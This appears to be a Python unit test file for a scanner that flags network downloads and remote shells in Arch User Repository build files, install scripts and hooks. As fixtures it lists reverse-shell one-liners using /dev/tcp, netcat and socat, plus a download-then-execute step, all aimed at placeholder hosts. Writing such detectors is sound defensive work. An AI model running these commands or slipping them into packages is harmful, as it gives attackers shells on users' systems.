from __future__ import annotations

import time
import unittest

from aur_diff_sentinel.rules import (
    _ARGUMENT_OR_VARIABLE_RE,
    _BASH_SOCKET_RE,
    _NETCAT_EXEC_RE,
    _ONLY_AN_ARRAY_RE,
)
from aur_diff_sentinel.scanner import scan_diff_text, scan_text

URL = "https://x.example/f"
RULE_IDS = {"network-in-build", "network-in-scriptlet", "remote-shell"}


def _found(text: str, filename: str) -> set[str]:
    """The rules of this file that report ``text``."""
    return {finding.rule_id for finding in scan_text(text, filename=filename)} & RULE_IDS


def _in_function(line: str, name: str = "post_install") -> str:
    return f"{name}() {{\n  {line}\n}}\n"


class NetworkInScriptletTests(unittest.TestCase):
    def test_network_commands_in_an_install_script_are_reported(self) -> None:
        for line in (
            f"curl -o /tmp/f {URL}",
            f"curl {URL} > /usr/bin/f",
            f"/usr/bin/wget -q {URL}",
            "wget x.example",
            'curl "$_url"',
            f"if true; then wget {URL}; fi",
            f"sudo -u nobody curl {URL}",
            f"x=$(curl {URL})",
            f"bash -c 'curl -O {URL}'",
            f"git clone {URL} /opt/f",
            "pip install x",
            "cargo install x",
            "go get x",
        ):
            with self.subTest(line=line):
                self.assertEqual(_found(_in_function(line), "x.install"), {"network-in-scriptlet"})

    def test_a_download_run_in_a_second_step_is_reported_when_an_existing_script_changes(self) -> None:
        diff = (
            "--- a/x.install\n+++ b/x.install\n@@ -1,3 +1,5 @@\n post_install() {\n   true\n"
            f"+  curl -o /tmp/f {URL}\n+  bash /tmp/f\n }}\n"
        )
        found = [(f.rule_id, f.target_line_number) for f in scan_diff_text(diff)]
        self.assertEqual(found, [("network-in-scriptlet", 3)])

    def test_helper_functions_and_top_level_of_an_install_script_are_covered(self) -> None:
        self.assertEqual(_found(_in_function(f"curl -O {URL}", "_get"), "x.install"), {"network-in-scriptlet"})
        self.assertEqual(_found(f"curl -O {URL}\n", "x.install"), {"network-in-scriptlet"})

    def test_an_install_script_with_another_name_is_covered(self) -> None:
        findings = scan_text(f"curl -O {URL}\n", filename="setup", scriptlet_files={"setup"})
        self.assertIn("network-in-scriptlet", {finding.rule_id for finding in findings})

    def test_hooks_are_covered(self) -> None:
        for command in (f"/usr/bin/curl -o /tmp/f {URL}", f"/bin/sh -c 'wget {URL}'"):
            with self.subTest(command=command):
                self.assertEqual(_found(f"[Action]\nExec = {command}\n", "x.hook"), {"network-in-scriptlet"})

    def test_text_that_names_a_tool_is_not_reported(self) -> None:
        for line in (
            f'echo "Run: curl -O {URL}"',
            f"echo 'x; wget {URL}'",
            f"# curl -O {URL}",
            "command -v curl >/dev/null",
            "pacman -Q wget",
            "rm -f /etc/curl",
            "git config --system x y",
            "systemctl daemon-reload",
            # Lines of a here-document or of a long string.
            "curl",
            "https://wiki.archlinux.org/title/Wget",
            "https://github.com/curl/curl for the details",
        ):
            with self.subTest(line=line):
                self.assertEqual(_found(_in_function(line), "x.install"), set())
        self.assertEqual(_found("[Trigger]\nTarget = usr/bin/curl\n[Action]\nExec = /usr/bin/true\n", "x.hook"), set())

    def test_javascript_package_managers_keep_their_own_rule(self) -> None:
        ids = {f.rule_id for f in scan_text(_in_function("npm install x"), filename="x.install")}
        self.assertIn("scriptlet-package-manager", ids)
        self.assertNotIn("network-in-scriptlet", ids)


class NetworkOutsideBuildFunctionsTests(unittest.TestCase):
    def test_commands_at_the_top_level_and_in_helper_functions_are_reported(self) -> None:
        for line in (
            f"curl -O {URL}",
            f"wget {URL}",
            "curl x.example/f",
            "wget 192.0.2.1",
            "curl 192.0.2.1:8080",
            'wget "$_url"',
            'curl "$_url&a=b"',
            'x=() wget "$_url"',
            f"_v=$(curl -s {URL})",
            '_v="$(curl "$_url")"',
            f"git clone {URL}",
            "pip install x",
            "npm install",
            "yarn install",
        ):
            for text in (f"{line}\n", _in_function(line, "_get")):
                with self.subTest(text=text):
                    self.assertEqual(_found(text, "PKGBUILD"), {"network-in-build"})

    def test_a_command_in_an_array_is_reported(self) -> None:
        for text in (f'source=("$(curl -s {URL})")\n', '_a=(`curl "$_u"`)\n', '_a=("`wget "$_u"`")\n', '_a=(x "$(wget "$_u")")\n'):
            with self.subTest(text=text):
                self.assertEqual(_found(text, "PKGBUILD"), {"network-in-build"})

    def test_words_of_arrays_and_strings_are_not_reported(self) -> None:
        for text in (
            "depends=(gtk3 curl wget nodejs)\n",
            'depends=(gtk3 curl "$_electron")\n',
            'depends=(gtk3 curl "$_electron"\n  nss)\n',
            "depends+=(gtk3 wget ${_electron}) # why\n",
            "depends=('gtk3' 'curl' \"${_name}-data=${pkgver}\")\n",
            'provides=(x wget "wget=$pkgver")\n',
            'provides=(\n  wget "$_name=$pkgver"\n)\n',
            "depends=(gtk3 wget 'curl>=8' libcurl.so webkit2gtk-4.1)\n",
            "makedepends=(\n  curl\n  git\n  npm\n  yarn\n)\n",
            "makedepends=(\n  curl git\n  npm yarn git\n)\n",
            "makedepends=(\n  'nodejs' 'yarn' )\n",
            "optdepends=(\n  'curl: to fetch http://x.example/f'\n  'wget: the same'\n)\n",
            'source=(x.patch "git+https://github.com/curl/curl" "https://x.example/f")\n',
            'source=(\n  "https://x.example/wget" "https://x.example/f"\n)\n',
            "pkgdesc='A front end; curl -O and more'\n",
            f"# curl -O {URL}\n",
        ):
            with self.subTest(text=text):
                self.assertEqual(_found(text, "PKGBUILD"), set())

    def test_other_files_are_not_covered(self) -> None:
        for filename in ("x.sh", ".SRCINFO", "README", "PKGBUILD.txt"):
            with self.subTest(filename=filename):
                self.assertEqual(_found(f"curl -O {URL}\n", filename), set())

    def test_a_file_named_after_its_package_is_covered(self) -> None:
        self.assertEqual(_found(f"curl -O {URL}\n", "dir/x.PKGBUILD"), {"network-in-build"})

    def test_the_patterns_are_linear(self) -> None:
        started = time.monotonic()
        for line in (f"x=({' ' * 200_000}(", f"x=({'a ' * 100_000}) y", f"{'x' * 200_000}", f"-{'a' * 200_000}", f"${'a' * 200_000}="):
            _ONLY_AN_ARRAY_RE.match(line)
            _NETCAT_EXEC_RE.match(line)
            _ARGUMENT_OR_VARIABLE_RE.search(line)
            _BASH_SOCKET_RE.search(line)
        self.assertLess(time.monotonic() - started, 1)

    def test_the_function_is_named_when_only_the_whole_file_shows_it(self) -> None:
        new_text = "build() {\n" + "  make\n" * 9 + f"  curl -O {URL}\n}}\n"
        diff = f"--- a/PKGBUILD\n+++ b/PKGBUILD\n@@ -10 +10,2 @@\n   make\n+  curl -O {URL}\n"
        findings = scan_diff_text(diff, new_texts={"PKGBUILD": new_text})
        self.assertEqual([(f.rule_id, f.function_name) for f in findings], [("network-in-build", "build")])


class RemoteShellTests(unittest.TestCase):
    def test_remote_shells_are_reported_in_every_file(self) -> None:
        for line in (
            "bash -i >& /dev/tcp/192.0.2.1/99 0>&1",
            "exec 5<>/dev/udp/x.example/99",
            'cat < /dev/tcp/"$h"/99',
            "_d=/dev/tcp/x.example/99",
            "nc -e /bin/sh x.example 99",
            "nc x.example 99 -e/bin/sh",
            "nc -lvpe 99 /bin/sh",
            "netcat -c 'bash -i' x.example 99",
            "ncat x.example 99 --exec /bin/sh",
            "ncat --sh-exec=sh x.example 99",
            "nohup nc -e /bin/sh x.example 99 &",
            "socat TCP:x.example:99 EXEC:/bin/sh",
            "socat tcp-connect:x.example:99 exec:'bash -li',pty",
            "socat TCP-LISTEN:99 SYSTEM:sh",
        ):
            for filename, function in (("x.install", "post_install"), ("PKGBUILD", "build"), ("PKGBUILD", "_x"), ("x.sh", "x")):
                with self.subTest(line=line, filename=filename, function=function):
                    self.assertEqual(_found(_in_function(line, function), filename), {"remote-shell"})

    def test_other_uses_of_the_same_tools_and_names_are_not_reported(self) -> None:
        for line in (
            "nc -z localhost 80",
            "nc -C x.example 80",
            "ncat --recv-only x.example 80",
            "nc --close x.example 80",
            "socat TCP-LISTEN:80,fork TCP:x.example:80",
            "echo nc -e /bin/sh",
            'echo "Bash was built without /dev/tcp"',
            "# bash -i >& /dev/tcp/192.0.2.1/99",
            "true  # not through /dev/tcp/192.0.2.1/99",
            "ls /dev/tcpfoo/x",
        ):
            with self.subTest(line=line):
                self.assertEqual(_found(_in_function(line), "x.install"), set())
        self.assertEqual(_found("optdepends=(\n  nc\n  socat\n)\n", "PKGBUILD"), set())


class NewDependencyTests(unittest.TestCase):
    def test_a_combination_is_reported_on_its_first_line_also_outside_functions(self) -> None:
        new_text = 'pkgname=x\ndepends=(glibc)\neval "$a"\nbuild() {\n  sudo true\n}\n'
        diff = (
            "--- a/PKGBUILD\n+++ b/PKGBUILD\n@@ -1,3 +1,6 @@\n pkgname=x\n+depends=(glibc)\n"
            '+eval "$a"\n build() {\n+  sudo true\n }\n'
        )
        for new_texts in (None, {"PKGBUILD": new_text}):
            with self.subTest(new_texts=new_texts):
                findings = scan_diff_text(diff, new_texts=new_texts)
                self.assertEqual(
                    [f.target_line_number for f in findings if f.rule_id == "dependency-with-risk-signals"], [3]
                )

    def test_the_new_rules_count_as_risk_signals_beside_a_new_dependency(self) -> None:
        dependency = "--- a/PKGBUILD\n+++ b/PKGBUILD\n@@ -1 +1,2 @@\n pkgname=x\n+depends=(glibc)\n"
        for line in (f"curl -O {URL}", "nc -e /bin/sh x.example 99"):
            script = f"--- a/x.install\n+++ b/x.install\n@@ -1,2 +1,3 @@\n post_install() {{\n+  {line}\n }}\n"
            with self.subTest(line=line):
                ids = {finding.rule_id for finding in scan_diff_text(dependency + script)}
                self.assertIn("dependency-with-risk-signals", ids)
